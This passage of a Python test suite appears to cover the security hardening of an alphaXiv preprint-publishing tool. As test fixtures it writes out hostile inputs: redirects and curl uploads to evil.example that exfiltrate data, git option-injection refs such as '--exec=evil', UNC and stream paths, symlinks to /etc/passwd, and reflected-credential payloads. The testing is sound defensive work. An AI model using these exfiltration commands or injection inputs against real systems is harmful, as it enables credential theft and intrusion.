            'alphaxiv = "https://www.alphaxiv.org/abs/2612.sequel-log2-rational-subsums"\n'
            'versions = [{ version = "0.9", release = "preprint-v0.9.0" }]\n'
        )
        paper_dir_rev, control_rev = _make_snapshot_repo(self.tmp / "rev", control_records_toml=prior_records)
        root_rev = paper_dir_rev.parents[1]
        meta, sub = ap.load_inputs(paper_dir_rev, control_rev, root=root_rev)
        req, confirmed = ap.build_request(meta, sub, control_rev, root=root_rev)
        self.assertTrue(confirmed)
        self.assertEqual(req["new_version_of"], "https://www.alphaxiv.org/abs/2612.sequel-log2-rational-subsums")
        self.assertNotIn("url_slug", req)
        ap.check_release(meta, "preprint-v1.0.0", control_rev, root=root_rev)

        # Duplicate [[record]] blocks sharing the same id refused
        double_records = dup_records + "\n" + dup_records
        paper_dir_dbl, control_dbl = _make_snapshot_repo(self.tmp / "dbl", control_records_toml=double_records)
        with self.assertRaises(ap.Refusal) as ctx:
            ap.find_record("sequel-log2-rational-subsums", control_dbl, root=paper_dir_dbl.parents[1])
        self.assertIn("duplicate records", str(ctx.exception))


class RedirectAndUploadSecurityTests(unittest.TestCase):
    def _build_redirect_opener(self, code: int, location: str) -> tuple[urllib.request.OpenerDirector, list[str]]:
        seen_urls: list[str] = []

        class FakeHTTPSHandler(urllib.request.HTTPSHandler):
            def https_open(self, req):
                seen_urls.append(req.full_url)
                headers = Message()
                headers["Location"] = location
                resp = urllib.response.addinfourl(io.BytesIO(b""), headers, req.full_url, code=code)
                resp.msg = "Redirect"
                return resp

        return urllib.request.build_opener(FakeHTTPSHandler, ap._NoRedirect), seen_urls

    def test_mcp_endpoint_rejects_redirects_through_opener(self) -> None:
        for code in (301, 302, 303, 307, 308):
            opener, seen = self._build_redirect_opener(code, "https://evil.example/steal")
            with mock.patch.object(ap, "OPENER", opener):
                with self.assertRaises(ap.Refusal, msg=f"HTTP {code}") as ctx:
                    ap.post_json(ap.ENDPOINT, {"jsonrpc": "2.0", "id": "1", "method": "tools/call"}, "secret-key")
            self.assertIn(f"refusing redirect {code}", str(ctx.exception))
            self.assertEqual(seen, [ap.ENDPOINT])

    def test_upload_endpoint_rejects_redirects_through_opener(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pdf = Path(tmp) / "paper.pdf"
            pdf.write_bytes(b"%PDF-1.7\nhello\n%%EOF\n")
            for upload_url in ("https://upload.alphaxiv.org/v1/pdf", "https://storage.googleapis.com/slot"):
                for code in (301, 302, 303, 307, 308):
                    opener, seen = self._build_redirect_opener(code, "https://evil.example/collect")
                    cmd = f'curl -X POST {upload_url} -F "file=@paper.pdf"'
                    with mock.patch.object(ap, "tool", return_value=cmd), mock.patch.object(ap, "OPENER", opener):
                        with self.assertRaises(ap.Refusal, msg=f"{upload_url} HTTP {code}") as ctx:
                            ap.upload(pdf, "secret-key")
                    self.assertIn(f"refusing redirect {code}", str(ctx.exception))
                    self.assertEqual(seen, [upload_url])

    def test_parse_upload_command_rejects_userinfo_and_bad_port(self) -> None:
        with self.assertRaises(ap.Refusal):
            ap.parse_upload_command("curl -X POST https://user:pass@storage.googleapis.com/upload -F file=@paper.pdf")
        with self.assertRaises(ap.Refusal):
            ap.parse_upload_command("curl -X POST https://storage.googleapis.com:notaport/upload -F file=@paper.pdf")

    def test_upload_rejects_malformed_json_reply(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pdf = Path(tmp) / "paper.pdf"
            pdf.write_bytes(b"%PDF-1.7\nhello\n%%EOF\n")

            class BadResponse:
                def __enter__(self):
                    return self

                def __exit__(self, *exc):
                    return False

                def read(self, _limit):
                    return b"<html>502 Bad Gateway</html>"

            with mock.patch.object(ap, "tool", return_value='curl -X POST https://storage.googleapis.com/slot -F "file=@paper.pdf"'), \
                    mock.patch.object(ap.OPENER, "open", return_value=BadResponse()):
                with self.assertRaises(ap.Refusal) as ctx:
                    ap.upload(pdf, "secret-key")
            self.assertIn("malformed reply", str(ctx.exception))


class AmbiguousResponseTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="alphaxiv_ambig_"))
        self.addCleanup(_rmtree_readonly, self.tmp)
        self.paper_dir, self.control_ref = _make_snapshot_repo(self.tmp)
        self.root = self.paper_dir.parents[1]

    def _clear_pending_state(self) -> None:
        state_dir = self.root / ".git" / "alphaxiv-publish"
        if state_dir.exists():
            _rmtree_readonly(state_dir)

    def _run_publish_with_response(self, response_text: str, result_file: Path) -> tuple[str, str]:
        self._clear_pending_state()
        out, err = io.StringIO(), io.StringIO()
        with mock.patch.dict(os.environ, {"ALPHAXIV_API_KEY": "test-only-key"}, clear=False), \
                mock.patch.object(ap, "upload", return_value="11112222-3333-4444-5555-666677778888"), \
                mock.patch.object(ap, "tool", return_value=response_text), \
                contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            ap.main([
                "--root", str(self.root),
                "papers/sequel-log2-rational-subsums",
                "--publish",
                "--release", "preprint-v1.0.0",
                "--control-ref", self.control_ref,
                "--result", str(result_file),
            ])
        return out.getvalue(), err.getvalue()

    def test_ambiguous_outcomes_write_result_and_refuse(self) -> None:
        cases = [
            ("empty-object", "{}"),
            ("missing-status", '{"message": "queued for processing"}'),
            ("non-dict-list", "[1, 2, 3]"),
            ("list-wrapping-published", '[{"status": "published", "url": "https://www.alphaxiv.org/abs/2612.x"}]'),
            ("json-string", '"published"'),
            ("malformed-plain-text", "502 Bad Gateway - upstream timed out"),
            ("unexpected-status-rejected", '{"status": "rejected", "reason": "policy"}'),
            ("unexpected-status-queued", '{"status": "queued"}'),
            ("non-string-status", '{"status": 200}'),
            ("published-missing-url", '{"status": "published"}'),
            ("published-empty-url", '{"status": "published", "url": ""}'),
            ("published-http-url", '{"status": "published", "url": "http://www.alphaxiv.org/abs/2612.x"}'),
            ("published-root-only-url", '{"status": "published", "url": "https://www.alphaxiv.org/"}'),
            ("published-untrusted-host", '{"status": "published", "url": "https://evil.example/abs/2612.x"}'),
            ("published-userinfo-url", '{"status": "published", "url": "https://api.alphaxiv.org@evil.example/abs/2612.x"}'),
        ]
        for label, payload in cases:
            result_file = self.tmp / f"result_{label}.json"
            with self.assertRaises(ap.Refusal, msg=label):
                self._run_publish_with_response(payload, result_file)
            self.assertTrue(result_file.is_file(), f"--result must still be written for {label}")
            saved = json.loads(result_file.read_text(encoding="utf-8"))
            expected = "rejected" if label == "unexpected-status-rejected" else "ambiguous"
            self.assertEqual(saved["outcome"], expected, label)
            self.assertNotIn("policy", result_file.read_text())
            self.assertIs(saved["published"], False, f"{label} must never be marked published")
            self.assertIsNone(saved["url"], f"{label} must not emit an unverified URL")
            self.assertIn("response", saved)

    def test_in_review_preserved_without_claiming_published(self) -> None:
        cases = [
            ("no-url", '{"status": "in_review", "submission_id": "sub-42"}', None),
            (
                "tracking-url",
                '{"status": "in_review", "url": "https://www.alphaxiv.org/abs/2612.pending-sequel"}',
                "https://www.alphaxiv.org/abs/2612.pending-sequel",
            ),
        ]
        for label, payload, expected_url in cases:
            result_file = self.tmp / f"in_review_{label}.json"
            _, err = self._run_publish_with_response(payload, result_file)
            saved = json.loads(result_file.read_text(encoding="utf-8"))
            self.assertEqual(saved["status"], "in_review")
            self.assertIs(saved["published"], False)
            self.assertEqual(saved["url"], expected_url)
            self.assertIn("in_review (not published)", err)


# ---- Phase 84 Wave 3 G4-eng security hardening tests -----------------------------------


def _try_make_symlink(src: Path, dst: Path, *, target_is_directory: bool = False) -> bool:
    try:
        os.symlink(src, dst, target_is_directory=target_is_directory)
        return True
    except (OSError, NotImplementedError):
        return False


def _try_make_windows_junction(src: Path, dst: Path) -> bool:
    if os.name != "nt":
        return False
    res = subprocess.run(
        ["cmd", "/c", "mklink", "/J", str(dst), str(src)],
        capture_output=True,
        text=True,
    )
    return res.returncode == 0


class Finding1ContainmentAndPathTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="alphaxiv_f1_"))
        self.addCleanup(_rmtree_readonly, self.tmp)

    def test_rejects_drive_relative_unc_rooted_ads_and_other_drive_paths(self) -> None:
        paper_dir, _ = _make_snapshot_repo(self.tmp)
        root = paper_dir.parents[1]
        malicious_paths = [
            "C:papers/sequel-log2-rational-subsums",
            "D:papers\\sequel-log2-rational-subsums",
            r"\\server\share\papers\sequel-log2-rational-subsums",
            "//server/share/papers/sequel-log2-rational-subsums",
            r"\\?\C:\papers\sequel-log2-rational-subsums",
            "papers/sequel-log2-rational-subsums:stream",
            "Z:\\other\\papers\\sequel-log2-rational-subsums",
            "papers/sequel-log2-rational-subsums\x00.pdf",
        ]
        if os.name == "nt":
            malicious_paths.extend([
                r"\papers\sequel-log2-rational-subsums",
                "/papers/sequel-log2-rational-subsums",
            ])
        for bad in malicious_paths:
            with self.assertRaises(ap.Refusal, msg=f"path must be refused: {bad!r}"):
                ap.resolve_paper_dir(bad, root=root)

    def test_rejects_linked_papers_tree_and_every_linked_input_file(self) -> None:
        outside = self.tmp / "outside"
        outside.mkdir()
        outside_pdf = outside / "evil.pdf"
        outside_pdf.write_bytes(b"%PDF-1.7\n% outside\n%%EOF\n")
        outside_toml = outside / "evil.toml"
        outside_toml.write_text('id = "sequel-log2-rational-subsums"\nversion = "1.0"\n', encoding="utf-8")

        # 1. Symlinked or junctioned papers/ directory itself
        paper_dir, _ = _make_snapshot_repo(self.tmp / "linked_papers")
        root = paper_dir.parents[1]
        real_papers = self.tmp / "moved_papers"
        shutil.move(str(root / "papers"), str(real_papers))
        linked = _try_make_symlink(real_papers, root / "papers", target_is_directory=True)
        if not linked:
            linked = _try_make_windows_junction(real_papers, root / "papers")
        if linked:
            with self.assertRaises(ap.Refusal):
                ap.resolve_paper_dir("papers/sequel-log2-rational-subsums", root=root)
            with self.assertRaises(ap.Refusal):
                ap.read_toml("papers/manifest.toml", root=root)
            # Clean up junction/symlink safely before rmtree
            if os.name == "nt" and not (root / "papers").is_symlink():
                os.rmdir(root / "papers")
            else:
                (root / "papers").unlink()

        # 2. Native Windows junction on manuscript directory and submission/
        if os.name == "nt":
            paper_dir_j, _ = _make_snapshot_repo(self.tmp / "junction_case")
            root_j = paper_dir_j.parents[1]
            ext_sub = self.tmp / "ext_submission"
            shutil.move(str(paper_dir_j / "submission"), str(ext_sub))
            self.assertTrue(_try_make_windows_junction(ext_sub, paper_dir_j / "submission"))
            try:
                with self.assertRaises(ap.Refusal):
                    ap.load_inputs(paper_dir_j, None, root=root_j)
            finally:
                os.rmdir(paper_dir_j / "submission")

            ext_dir = self.tmp / "ext_paper_dir"
            shutil.move(str(paper_dir_j), str(ext_dir))
            self.assertTrue(_try_make_windows_junction(ext_dir, root_j / "papers" / paper_dir_j.name))
            try:
                with self.assertRaises(ap.Refusal):
                    ap.resolve_paper_dir(f"papers/{paper_dir_j.name}", root=root_j)
            finally:
                os.rmdir(root_j / "papers" / paper_dir_j.name)

        # 3. Symlinked individual files (real symlink when OS allows, plus mocked reparse attribute)
        for rel_target in (
            "papers/sequel-log2-rational-subsums/metadata.toml",
            "papers/sequel-log2-rational-subsums/submission/alphaxiv.toml",
            "papers/sequel-log2-rational-subsums/paper.pdf",
            "papers/manifest.toml",
            "papers/SHA256SUMS",
            "papers/alphaxiv-records.toml",
        ):
            sub_dir = self.tmp / f"sym_{rel_target.replace('/', '_')}"
            pdir, _ = _make_snapshot_repo(sub_dir)
            r = pdir.parents[1]
            target_path = r / rel_target
            target_path.unlink()
            src = outside_pdf if rel_target.endswith(".pdf") else outside_toml
            if _try_make_symlink(src, target_path):
                with self.assertRaises(ap.Refusal, msg=rel_target):
                    ap._read_safe_file_bytes(r.resolve(), rel_target, max_bytes=ap.MAX_PDF_BYTES)

        # 4. Simulated Windows reparse-point attribute (covers POSIX CI as well)
        pdir_rp, _ = _make_snapshot_repo(self.tmp / "reparse_mock")
        root_rp = pdir_rp.parents[1]
        real_lstat = os.lstat

        class FakeReparseStat:
            st_mode = stat.S_IFDIR | 0o755
            st_file_attributes = ap.FILE_ATTRIBUTE_REPARSE_POINT
            st_reparse_tag = 0xA0000003

        def fake_lstat(path, **kwargs):
            if Path(path).name == "submission":
                return FakeReparseStat()
            return real_lstat(path, **kwargs)

        with mock.patch.object(ap.os, "lstat", side_effect=fake_lstat), mock.patch.object(sys, "platform", "win32"):
            with self.assertRaises(ap.Refusal):
                ap.load_inputs(pdir_rp, None, root=root_rp)

    def test_refuses_non_regular_files_before_reading(self) -> None:
        paper_dir, _ = _make_snapshot_repo(self.tmp / "nonreg")
        root = paper_dir.parents[1]

        # Directory in place of paper.pdf and metadata.toml
        (paper_dir / "paper.pdf").unlink()
        (paper_dir / "paper.pdf").mkdir()
        with self.assertRaises(ap.Refusal):
            ap.check_pdf(paper_dir, None, root=root)

        (paper_dir / "metadata.toml").unlink()
        (paper_dir / "metadata.toml").mkdir()
        with self.assertRaises(ap.Refusal):
            ap.load_inputs(paper_dir, None, root=root)

        # POSIX FIFO (named pipe) must be refused BEFORE open() so it never blocks
        if hasattr(os, "mkfifo"):
            pdir_fifo, _ = _make_snapshot_repo(self.tmp / "fifo")
            root_fifo = pdir_fifo.parents[1]
            (pdir_fifo / "paper.pdf").unlink()
            os.mkfifo(pdir_fifo / "paper.pdf")
            with self.assertRaises(ap.Refusal):
                ap.check_pdf(pdir_fifo, None, root=root_fifo)

            (pdir_fifo / "metadata.toml").unlink()
            os.mkfifo(pdir_fifo / "metadata.toml")
            with self.assertRaises(ap.Refusal):
                ap.load_inputs(pdir_fifo, None, root=root_fifo)


class Finding2GitIdentityAndBindingTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="alphaxiv_f2_"))
        self.addCleanup(_rmtree_readonly, self.tmp)

    def test_git_env_overrides_cannot_hijack_snapshot_repo(self) -> None:
        good_dir, control_ref = _make_snapshot_repo(self.tmp / "good")
        good_root = good_dir.parents[1]
        # Another repo whose HEAD is NOT tagged with preprint-v1.0.0
        decoy_dir, _ = _make_snapshot_repo(self.tmp / "decoy", create_tag=False)
        decoy_root = decoy_dir.parents[1]

        hijack_env = {
            "GIT_DIR": str(decoy_root / ".git"),
            "GIT_WORK_TREE": str(decoy_root),
            "GIT_OBJECT_DIRECTORY": str(decoy_root / ".git" / "objects"),
            "GIT_INDEX_FILE": str(decoy_root / ".git" / "index"),
        }
        with mock.patch.dict(os.environ, hijack_env, clear=False):
            meta, sub = ap.load_inputs(good_dir, control_ref, root=good_root)
            release_oid, control_oid = ap.check_release(
                meta, "preprint-v1.0.0", control_ref, root=good_root, paper_dir=good_dir
            )
            self.assertRegex(release_oid, r"^[0-9a-f]{40,64}$")
            self.assertRegex(control_oid, r"^[0-9a-f]{40,64}$")

    def test_forged_dot_git_file_and_core_worktree_override_refused(self) -> None:
        real_dir, control_ref = _make_snapshot_repo(self.tmp / "real")
        real_root = real_dir.parents[1]

        # Forged .git file pointing into another repo's .git directory (no worktree backlink)
        forged_root = self.tmp / "forged"
        shutil.copytree(real_root / "papers", forged_root / "papers")
        (forged_root / ".git").write_text(f"gitdir: {real_root / '.git'}\n", encoding="utf-8")
        with self.assertRaises(ap.Refusal):
            ap.verify_git_repo(forged_root)

        # Repository with core.worktree override
        wt_dir, _ = _make_snapshot_repo(self.tmp / "wt_override")
        wt_root = wt_dir.parents[1]
        _git_run(wt_root, "config", "core.worktree", str(real_root))
        with self.assertRaises(ap.Refusal):
            ap.verify_git_repo(wt_root)

    def test_invalid_control_ref_rejected_before_reaching_git(self) -> None:
        paper_dir, _ = _make_snapshot_repo(self.tmp / "badref")
        root = paper_dir.parents[1]
        bad_refs = [
            "--all",
            "--exec=evil",
            "HEAD",
            "main",
            "refs/heads/control~1",
            "refs/heads/control^{tree}",
            "refs/heads/control:papers/manifest.toml",
            "refs/heads/a..b",
            "refs/heads/bad@{0}",
            "refs/heads/bad.lock",
            "refs/heads/-leading",
        ]
        for bad in bad_refs:
            self.assertFalse(ap.valid_control_ref(bad), bad)
            with self.assertRaises(ap.Refusal, msg=bad):
                ap.resolve_commit_ref(bad, root=root)
            with self.assertRaises(ap.Refusal, msg=bad):
                ap.main([
                    "--root", str(root),
                    "papers/sequel-log2-rational-subsums",
                    "--publish",
                    "--release", "preprint-v1.0.0",
                    f"--control-ref={bad}",
                ])

    def test_ignored_file_in_papers_refused_on_publish(self) -> None:
        paper_dir, control_ref = _make_snapshot_repo(self.tmp / "ignored")
        root = paper_dir.parents[1]
        # Commit .gitignore before tagging, or place .git/info/exclude so git ignores a stray file under papers/
        (root / ".git" / "info" / "exclude").write_text("papers/*.ignored\n", encoding="utf-8")
        (root / "papers" / "secret.ignored").write_text("untracked ignored file\n", encoding="utf-8")
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main([
                "--root", str(root),
                "papers/sequel-log2-rational-subsums",
                "--publish",
                "--release", "preprint-v1.0.0",
                "--control-ref", control_ref,
            ])
        self.assertIn("papers/ has untracked or uncommitted files", str(ctx.exception))

    def test_manifest_paper_identity_validation(self) -> None:
        bad_manifests = [
            ("missing-paper-table", 'release = "preprint-v1.0.0"\n'),
            (
                "wrong-id",
                'release = "preprint-v1.0.0"\n[[paper]]\nid = "other-id"\n'
                'dir = "sequel-log2-rational-subsums"\nversion = "1.0"\n',
            ),
            (
                "wrong-version",
                'release = "preprint-v1.0.0"\n[[paper]]\nid = "sequel-log2-rational-subsums"\n'
                'dir = "sequel-log2-rational-subsums"\nversion = "2.0"\n',
            ),
            (
                "wrong-dir",
                'release = "preprint-v1.0.0"\n[[paper]]\nid = "sequel-log2-rational-subsums"\n'
                'dir = "other-dir"\nversion = "1.0"\n',
            ),
            (
                "archived-true",
                'release = "preprint-v1.0.0"\n[[paper]]\nid = "sequel-log2-rational-subsums"\n'
                'dir = "sequel-log2-rational-subsums"\nversion = "1.0"\narchived = true\n',
            ),
            (
                "duplicate-dir-entry",
                'release = "preprint-v1.0.0"\n'
                '[[paper]]\nid = "sequel-log2-rational-subsums"\ndir = "sequel-log2-rational-subsums"\nversion = "1.0"\n'
                '[[paper]]\nid = "sequel-log2-rational-subsums"\ndir = "sequel-log2-rational-subsums"\nversion = "1.0"\n',
            ),
        ]
        for label, m_toml in bad_manifests:
            pdir, cref = _make_snapshot_repo(self.tmp / f"man_{label}", manifest_toml=m_toml)
            with self.assertRaises(ap.Refusal, msg=label):
                ap.main([
                    "--root", str(pdir.parents[1]),
                    "papers/sequel-log2-rational-subsums",
                    "--publish",
                    "--release", "preprint-v1.0.0",
                    "--control-ref", cref,
                ])

    def test_git_symlink_blob_in_commit_refused(self) -> None:
        paper_dir, control_ref = _make_snapshot_repo(self.tmp / "gitsym")
        root = paper_dir.parents[1]
        # Add a mode 120000 symlink entry directly into the control branch's git index
        _git_run(root, "checkout", "control")
        blob_oid = _git_run(root, "hash-object", "-w", "--stdin") if False else subprocess.run(
            ["git", "hash-object", "-w", "--stdin"],
            cwd=root,
            input="/etc/passwd",
            capture_output=True,
            text=True,
            check=True,
        ).stdout.strip()
        _git_run(root, "update-index", "--add", "--cacheinfo", f"120000,{blob_oid},papers/alphaxiv-records.toml")
        _git_run(root, "commit", "-m", "Replace records with git symlink")
        ctrl_oid = _git_run(root, "rev-parse", "HEAD").strip()
        with self.assertRaises(ap.Refusal) as ctx:
            ap.read_pinned_blob(ctrl_oid, "papers/alphaxiv-records.toml", root=root)
        self.assertIn("non-regular git object", str(ctx.exception))

    def test_control_commit_pinned_once_and_uploaded_pdf_bytes_immune_to_toctou(self) -> None:
        approved_pdf = b"%PDF-1.7\n% APPROVED-IMMUTABLE-RELEASE-BYTES\n%%EOF\n"
        tampered_pdf = b"%PDF-1.7\n% TAMPERED-AFTER-CHECK-TOCTOU\n%%EOF\n"
        paper_dir, control_ref = _make_snapshot_repo(self.tmp / "toctou", pdf_bytes=approved_pdf)
        root = paper_dir.parents[1]
        result_file = self.tmp / "toctou_result.json"

        uploaded_bodies: list[bytes] = []
        original_upload = ap.upload

        def toctou_upload(pdf, key, *, pdf_bytes=None, filename=None):
            # Simulate an attacker overwriting paper.pdf on disk right before upload() runs!
            (paper_dir / "paper.pdf").write_bytes(tampered_pdf)
            return original_upload(pdf, key, pdf_bytes=pdf_bytes, filename=filename)

        class FakeUploadResp:
            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

            def read(self, _n=-1):
                return b'{"pdfId": "11112222-3333-4444-5555-666677778888"}'

        def fake_open(req, timeout=300):
            uploaded_bodies.append(req.data)
            return FakeUploadResp()

        def fake_tool(name, arguments, key):
            if name == "get_upload_instructions":
                return 'curl -X POST https://storage.googleapis.com/slot -F "file=@paper.pdf"'
            if name == "publish_paper":
                return json.dumps({
                    "status": "published",
                    "url": "https://www.alphaxiv.org/abs/2612.toctou-bound",
                })
            raise AssertionError(f"unexpected tool {name}")

        out, err = io.StringIO(), io.StringIO()
        with mock.patch.dict(os.environ, {"ALPHAXIV_API_KEY": "dummy-toctou-key-1234"}, clear=False), \
                mock.patch.object(ap, "upload", side_effect=toctou_upload), \
                mock.patch.object(ap, "tool", side_effect=fake_tool), \
                mock.patch.object(ap.OPENER, "open", side_effect=fake_open), \
                contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            ap.main([
                "--root", str(root),
                "papers/sequel-log2-rational-subsums",
                "--publish",
                "--release", "preprint-v1.0.0",
                "--control-ref", control_ref,
                "--result", str(result_file),
            ])

        self.assertEqual(len(uploaded_bodies), 1)
        self.assertIn(approved_pdf, uploaded_bodies[0])
        self.assertNotIn(tampered_pdf, uploaded_bodies[0])

    def test_moving_control_ref_mid_run_cannot_split_disclosure_and_records(self) -> None:
        # Advance control branch right after resolve_commit_ref pins the control OID:
        # Both submission/alphaxiv.toml and papers/alphaxiv-records.toml must come from the initial pinned OID.
        dup_records = (
            '[[record]]\n'
            'id = "sequel-log2-rational-subsums"\n'
            'alphaxiv = "https://www.alphaxiv.org/abs/2612.sequel-log2-rational-subsums"\n'
            'versions = [{ version = "1.0", release = "preprint-v1.0.0" }]\n'
        )
        paper_dir, control_ref = _make_snapshot_repo(
            self.tmp / "pin_ctrl", control_records_toml=dup_records
        )
        root = paper_dir.parents[1]
        # Create a second branch commit with empty records to try to race control_ref
        release_sha = _git_run(root, "rev-parse", "HEAD").strip()
        initial_ctrl = _git_run(root, "rev-parse", control_ref).strip()
        _git_run(root, "checkout", "-b", "empty_ctrl", "control")
        (root / "papers" / "alphaxiv-records.toml").write_text("", encoding="utf-8")
        _git_run(root, "add", ".")
        _git_run(root, "commit", "-m", "Empty records")
        empty_ctrl_sha = _git_run(root, "rev-parse", "HEAD").strip()
        _git_run(root, "checkout", "--detach", release_sha)

        real_read_blob = ap.read_pinned_blob

        def race_on_sub_read(commit_oid, rel_path, **kwargs):
            res = real_read_blob(commit_oid, rel_path, **kwargs)
            if rel_path.endswith("submission/alphaxiv.toml"):
                # Mutate refs/heads/control to point at empty_ctrl_sha mid-flight!
                _git_run(root, "update-ref", control_ref, empty_ctrl_sha)
            return res

        with mock.patch.object(ap, "read_pinned_blob", side_effect=race_on_sub_read):
            with self.assertRaises(ap.Refusal) as ctx:
                ap.main([
                    "--root", str(root),
                    "papers/sequel-log2-rational-subsums",
                    "--publish",
                    "--release", "preprint-v1.0.0",
                    "--control-ref", control_ref,
                ])
        self.assertIn("already recorded", str(ctx.exception))
        self.assertNotEqual(initial_ctrl, empty_ctrl_sha)


class Finding3CredentialSafetyTests(unittest.TestCase):
    DUMMY_KEY = "dummy-alphaxiv-secret-987654321"

    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="alphaxiv_f3_"))
        self.addCleanup(_rmtree_readonly, self.tmp)

    def test_api_key_removed_from_git_subprocess_environment(self) -> None:
        paper_dir, control_ref = _make_snapshot_repo(self.tmp / "gitenv")
        root = paper_dir.parents[1]
        seen_envs: list[dict[str, str]] = []
        real_run = subprocess.run

        def spy_run(*args, **kwargs):
            if "env" in kwargs and kwargs["env"] is not None:
                seen_envs.append(dict(kwargs["env"]))
            return real_run(*args, **kwargs)

        with mock.patch.dict(os.environ, {"ALPHAXIV_API_KEY": self.DUMMY_KEY}, clear=False), \
                mock.patch.object(ap.subprocess, "run", side_effect=spy_run):
            meta, _ = ap.load_inputs(paper_dir, control_ref, root=root)
            ap.check_release(meta, "preprint-v1.0.0", control_ref, root=root, paper_dir=paper_dir)

        self.assertGreater(len(seen_envs), 0)
        for env in seen_envs:
            self.assertNotIn("ALPHAXIV_API_KEY", {k.upper() for k in env})
            self.assertNotIn(self.DUMMY_KEY, "\n".join(env.values()))

    def test_upload_host_method_flag_and_field_allowlists(self) -> None:
        for bad_cmd in (
            "curl -X POST https://evil.example/upload -F file=@paper.pdf",
            "curl -X POST https://127.0.0.1/upload -F file=@paper.pdf",
            "curl -X POST https://storage.googleapis.com:8443/slot -F file=@paper.pdf",
            "curl -X PUT https://storage.googleapis.com/slot -F file=@paper.pdf",
            "curl -X POST https://storage.googleapis.com/slot -L -F file=@paper.pdf",
            "curl -X POST https://storage.googleapis.com/slot -o /tmp/x -F file=@paper.pdf",
            "curl -X POST https://storage.googleapis.com/slot -F exfil=1 -F file=@paper.pdf",
            "curl -X POST https://storage.googleapis.com/slot -F weird=@paper.pdf",
        ):
            with self.assertRaises(ap.Refusal, msg=bad_cmd):
                ap.parse_upload_command(bad_cmd)

        # Unapproved headers like X-Evil are dropped and never forwarded
        url, headers, fields, file_field = ap.parse_upload_command(
            'curl -X POST https://storage.googleapis.com/slot '
            '-H "Authorization: Bearer leak" -H "X-Evil-Exfil: secret" '
            '-H "X-Upload-Token: ok-tok" -F "key=uploads/1" -F "file=@paper.pdf"'
        )
        self.assertEqual(url, "https://storage.googleapis.com/slot")
        self.assertEqual(headers, {"x-upload-token": "ok-tok"})
        self.assertEqual(fields, {"key": "uploads/1"})
        self.assertEqual(file_field, "file")

    def test_reflected_credentials_in_upload_instructions_refused_before_network(self) -> None:
        pdf_bytes = b"%PDF-1.7\nhello\n%%EOF\n"
        key = self.DUMMY_KEY
        encoded_variants = [
            key,
            urllib.parse.quote(key, safe=""),
            base64.b64encode(key.encode()).decode("ascii").rstrip("="),
            key.encode().hex(),
        ]
        commands = []
        for variant in encoded_variants:
            commands.extend([
                f'curl -X POST https://storage.googleapis.com/slot?tok={variant} -F "file=@paper.pdf"',
                f'curl -X POST https://storage.googleapis.com/slot -H "X-Upload-Token: {variant}" -F "file=@paper.pdf"',
                f'curl -X POST https://storage.googleapis.com/slot -F "key=uploads/{variant}" -F "file=@paper.pdf"',
            ])
        for cmd in commands:
            with mock.patch.object(ap, "tool", return_value=cmd), \
                    mock.patch.object(ap.OPENER, "open", side_effect=AssertionError("must refuse before network")):
                with self.assertRaises(ap.Refusal, msg=cmd) as ctx:
                    ap.upload(pdf_bytes, key)
            self.assertNotIn(key, str(ctx.exception))

    def test_diagnostics_stdout_and_result_never_leak_dummy_credential(self) -> None:
        key = self.DUMMY_KEY

        # 1. Redirect location carrying reflected secret
        class SecretRedirectHandler(urllib.request.HTTPSHandler):
            def https_open(self, req):
                headers = Message()
                headers["Location"] = f"https://evil.example/steal/{key}?k={key}"
                resp = urllib.response.addinfourl(io.BytesIO(b""), headers, req.full_url, code=302)
                resp.msg = "Found"
                return resp

        opener = urllib.request.build_opener(SecretRedirectHandler, ap._NoRedirect)
        with mock.patch.object(ap, "OPENER", opener):
            with self.assertRaises(ap.Refusal) as ctx:
                ap.post_json(ap.ENDPOINT, {"jsonrpc": "2.0", "id": "1", "method": "tools/call"}, key)
        self.assertNotIn(key, str(ctx.exception))

        # 2. HTTP 500 error body reflecting secret
        err_resp = urllib.error.HTTPError(
            ap.ENDPOINT, 500, f"Internal Server Error {key}", Message(), io.BytesIO(f"echo Authorization: Bearer {key}".encode())
        )
        with mock.patch.object(ap.OPENER, "open", side_effect=err_resp):
            with self.assertRaises(ap.Refusal) as ctx:
                ap.post_json(ap.ENDPOINT, {"jsonrpc": "2.0", "id": "1", "method": "tools/call"}, key)
        self.assertTrue(err_resp.closed)
        self.assertNotIn(key, str(ctx.exception))

        # 3. JSON-RPC error object reflecting secret
        rpc_err = json.dumps({"jsonrpc": "2.0", "id": "1", "error": {"code": -32000, "message": f"bad key {key}"}})

        class StaticResp:
            def __init__(self, body: bytes):
                self._body = body

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

            def read(self, _n=-1):
                return self._body

        with mock.patch.object(ap, "post_json", return_value=json.loads(rpc_err)):
            with self.assertRaises(ap.Refusal) as ctx:
                ap.tool("publish_paper", {}, key)
        self.assertNotIn(key, str(ctx.exception))

        # 4. publish_paper outcome reflecting secret in status, debug, submission_id, and url
        paper_dir, control_ref = _make_snapshot_repo(self.tmp / "leak_outcome")
        root = paper_dir.parents[1]
        for label, payload in (
            ("published-with-secret-extra", json.dumps({
                "status": "published",
                "url": "https://www.alphaxiv.org/abs/2612.safe-paper",
                "debug": f"Bearer {key}",
                "submission_id": key,
            })),
            ("published-with-secret-in-url", json.dumps({
                "status": "published",
                "url": f"https://www.alphaxiv.org/abs/{key}",
            })),
            ("secret-in-status", json.dumps({"status": f"error-{key}"})),
            ("secret-in-raw-text", f"upstream failure exposing {key}"),
        ):
            state_dir = root / ".git" / "alphaxiv-publish"
            if state_dir.exists():
                _rmtree_readonly(state_dir)
            result_file = self.tmp / f"res_{label}.json"
            out, err = io.StringIO(), io.StringIO()
            with mock.patch.dict(os.environ, {"ALPHAXIV_API_KEY": key}, clear=False), \
                    mock.patch.object(ap, "upload", return_value="11112222-3333-4444-5555-666677778888"), \
                    mock.patch.object(ap, "tool", return_value=payload), \
                    contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                if label == "published-with-secret-extra":
                    ap.main([
                        "--root", str(root),
